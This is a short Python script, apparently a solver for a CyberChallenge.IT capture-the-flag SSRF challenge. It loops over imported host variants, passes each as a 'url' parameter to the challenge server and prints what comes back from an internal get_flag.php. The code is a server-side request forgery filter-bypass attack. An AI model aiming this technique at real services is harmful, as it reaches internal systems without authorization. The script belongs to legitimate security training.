import requests
import sys
import os

cartella_genitore = os.path.abspath(os.path.join(os.path.dirname(__file__), '..'))
sys.path.append(cartella_genitore)

from custom_host import variants

for var in variants:
    r = requests.get(f"http://ssrf4.challs.cyberchallenge.it/", params={"url":f"http://{var}/get_flag.php"})
    print(f"Variante: {var} --> {r.text}")